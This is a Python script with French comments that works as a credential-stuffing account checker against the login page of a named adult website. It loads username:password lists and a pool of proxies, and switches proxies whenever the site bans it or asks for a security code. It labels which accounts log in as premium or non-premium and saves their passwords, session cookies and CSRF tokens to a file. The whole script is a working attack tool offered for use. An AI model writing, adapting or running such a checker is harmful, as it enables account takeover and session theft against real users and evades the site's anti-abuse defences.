import requests
from requests.adapters import HTTPAdapter
from requests.packages.urllib3.util.retry import Retry
from bs4 import BeautifulSoup

# Fonction pour lire les comptes depuis un fichier
def load_accounts(filename):
    with open(filename, 'r') as file:
        accounts = []
        for line in file:
            if ':' in line:
                parts = line.strip().split(':')
                if len(parts) >= 2:  # On prend seulement les deux premières parties
                    accounts.append((parts[0], parts[1]))
    return accounts

# Fonction pour lire les proxies depuis un fichier
def load_proxies(filename):
    with open(filename, 'r') as file:
        proxies = [line.strip() for line in file if line.strip()]
    return proxies

# Fonction pour formater un proxy authentifié
def format_proxy(proxy):
    parts = proxy.split(':')
    if len(parts) == 4:  # Format: ip:port:username:password
        ip, port, username, password = parts
        return f"http://{username}:{password}@{ip}:{port}"
    elif len(parts) == 2:  # Format: ip:port
        ip, port = parts
        return f"http://{ip}:{port}"
    else:
        raise ValueError(f"Format de proxy invalide : {proxy}")

# Fonction pour effectuer une requête HTTP avec retry en cas de ban
def make_request(url, method, headers, data=None, proxy=None, cookies=None):
    session = requests.Session()
    retries = Retry(total=5, backoff_factor=0.1, status_forcelist=[500, 502, 503, 504])
    session.mount('http://', HTTPAdapter(max_retries=retries))
    session.mount('https://', HTTPAdapter(max_retries=retries))

    try:
        proxies = {"http": proxy, "https": proxy} if proxy else None
        if method == 'GET':
            response = session.get(url, headers=headers, proxies=proxies, timeout=15, cookies=cookies)
        elif method == 'POST':
            response = session.post(url, headers=headers, data=data, proxies=proxies, timeout=15, cookies=cookies)
        
        # Retourner à la fois la réponse et les cookies
        return response, response.cookies
        
    except requests.exceptions.RequestException as e:
        print(f"Erreur de requête avec le proxy {proxy}: {e}")
        return None, None

# Fonction pour extraire le token CSRF
def extract_csrf_token(html_content):
    """
    Extrait le token CSRF du contenu HTML
    """
    soup = BeautifulSoup(html_content, 'html.parser')
    csrf_token = soup.find('input', {'name': 'csrf_token'})  # ou le nom du champ CSRF
    if csrf_token:
        return csrf_token.get('value')
    return None

# Fonction pour extraire les cookies JavaScript du contenu HTML
def extract_js_cookies(html_content):
    """
    Extrait les cookies JavaScript du contenu HTML
    """
    soup = BeautifulSoup(html_content, 'html.parser')
    script_tags = soup.find_all('script')
    cookies = {}
    
    for script in script_tags:
        if script.string and 'document.cookie' in script.string:
            # Exemple de traitement pour un cookie JavaScript
            # document.cookie = "nom_cookie=valeur_cookie; path=/; expires=..."
            for line in script.string.split(';'):
                if 'document.cookie' in line:
                    cookie_parts = line.split('=')
                    if len(cookie_parts) >= 2:
                        cookie_name = cookie_parts[0].strip().replace('document.cookie', '').strip('"\'')
                        cookie_value = cookie_parts[1].split(';')[0].strip('"\'')
                        cookies[cookie_name] = cookie_value
    return cookies

# Fonction principale
def main():
    # Charger les comptes depuis un fichier
    accounts = load_accounts('comptes.txt')
    if not accounts:
        print("Aucun compte trouvé dans 'comptes.txt'.")
        return

    # Charger les proxies depuis un fichier
    proxies = load_proxies('proxies.txt')
    if not proxies:
        print("Aucun proxy trouvé dans 'proxies.txt'.")
        return

    # Headers personnalisés
    headers = {
        "accept": "text/html,application/xml,text/xml,*/*",
        "accept-language": "fr,fr-FR;q=0.9,en-US;q=0.8,en;q=0.7",
        "content-type": "application/x-www-form-urlencoded; charset=UTF-8",
        "sec-ch-ua": "\"Not(A:Brand\";v=\"99\", \"Google Chrome\";v=\"133\", \"Chromium\";v=\"133\"",
        "sec-ch-ua-mobile": "?0",
        "sec-ch-ua-platform": "\"Windows\"",
        "sec-fetch-dest": "empty",
        "sec-fetch-mode": "cors",
        "sec-fetch-site": "same-origin",
        "x-requested-with": "XMLHttpRequest",
        "referer": "https://www.sexemodel.com/"
    }

    # URL de connexion
    login_url = "https://www.sexemodel.com/users/login/"

    # Traiter chaque compte
    for username, password in accounts:
        proxy_index = 0
        cookies = None  # Initialiser les cookies
        
        while True:
            if proxy_index >= len(proxies):
                print(f"Plus de proxies disponibles pour {username}:{password}.")
                break

            proxy = proxies[proxy_index]
            proxy_index += 1

            try:
                formatted_proxy = format_proxy(proxy)
            except ValueError as e:
                print(f"Erreur de format de proxy : {e}")
                continue

            # Effectuer la requête GET initiale
            response, cookies = make_request(login_url, 'GET', headers, proxy=formatted_proxy, cookies=cookies)
            if response is None:
                continue

            # Effectuer la requête POST de connexion
            data = {
                "data[user]": username,
                "data[passwd]": password,
                "data[autologin]": "on"
            }
            response, cookies = make_request(login_url, 'POST', headers, data=data, proxy=formatted_proxy, cookies=cookies)
            if response is None:
                continue

            # Vérifier la réponse
            if response.status_code == 200:
                if "Nom d'utilisateur ou mot de passe invalide!" in response.text:
                    print(f"FAIL: {username}:{password}")
                    break
                elif "https://www.sexemodel.com/profiles/dash/" in response.url:
                    print(f"SUCCESS (PREMIUM): {username}:{password}")
                    # Vérifier et extraire le token CSRF après une connexion réussie
                    csrf_token = extract_csrf_token(response.text)
                    if csrf_token:
                        print(f"[DEBUG] Token CSRF trouvé pour {username}: {csrf_token}")
                    else:
                        print(f"[WARNING] Aucun token CSRF trouvé pour {username}")
                    
                    # Vérifier si les cookies ne sont pas vides
                    if cookies and cookies.get_dict():
                        print(f"[DEBUG] Cookies HTTP pour {username}: {cookies.get_dict()}")
                        # Sauvegarder les cookies et le token CSRF
                        cookie_str = '; '.join([f"{k}={v}" for k, v in cookies.get_dict().items()])
                        with open('user-cookies', 'a') as f:
                            f.write(f"{username}:{password}:{cookie_str}:{csrf_token}\n")
                    else:
                        print(f"SUCCESS (PREMIUM) MAIS SANS COOKIES: {username}:{password} - Non enregistré")
                    break
                elif "https://www.sexemodel.com/member_dashes/index/" in response.url:
                    print(f"SUCCESS (NON PREMIUM): {username}:{password}")
                    # Vérifier et extraire le token CSRF après une connexion réussie
                    csrf_token = extract_csrf_token(response.text)
                    if csrf_token:
                        print(f"[DEBUG] Token CSRF trouvé pour {username}: {csrf_token}")
                    else:
                        print(f"[WARNING] Aucun token CSRF trouvé pour {username}")
                    
                    # Vérifier si les cookies ne sont pas vides
                    if cookies and cookies.get_dict():
                        print(f"[DEBUG] Cookies HTTP pour {username}: {cookies.get_dict()}")
                        # Sauvegarder les cookies et le token CSRF
                        cookie_str = '; '.join([f"{k}={v}" for k, v in cookies.get_dict().items()])
                        with open('user-cookies', 'a') as f:
                            f.write(f"{username}:{password}:{cookie_str}:{csrf_token}\n")
                    else:
                        print(f"SUCCESS (NON PREMIUM) MAIS SANS COOKIES: {username}:{password} - Non enregistré")
                    break
                else:
                    print(f"SUCCESS (REDIRECTION INCONNUE): {username}:{password} - URL: {response.url}")
                    # Vérifier et extraire le token CSRF après une connexion réussie
                    csrf_token = extract_csrf_token(response.text)
                    if csrf_token:
                        print(f"[DEBUG] Token CSRF trouvé pour {username}: {csrf_token}")
                    else:
                        print(f"[WARNING] Aucun token CSRF trouvé pour {username}")
                    
                    # Vérifier si les cookies ne sont pas vides
                    if cookies and cookies.get_dict():
                        print(f"[DEBUG] Cookies HTTP pour {username}: {cookies.get_dict()}")
                        # Sauvegarder les cookies et le token CSRF
                        cookie_str = '; '.join([f"{k}={v}" for k, v in cookies.get_dict().items()])
                        with open('user-cookies', 'a') as f:
                            f.write(f"{username}:{password}:{cookie_str}:{csrf_token}\n")
                    else:
                        print(f"SUCCESS (REDIRECTION INCONNUE) MAIS SANS COOKIES: {username}:{password} - URL: {response.url} - Non enregistré")
                    break
            elif "Vous n'avez pas rempli le code de sécurité" in response.text:
                print(f"BAN: {username}:{password} - Changement de proxy")
                continue  # Nouvelle tentative avec un autre proxy
            else:
                print(f"BAN: {username}:{password} - Changement de proxy")
                continue  # Nouvelle tentative avec un autre proxy

if __name__ == "__main__":
    main()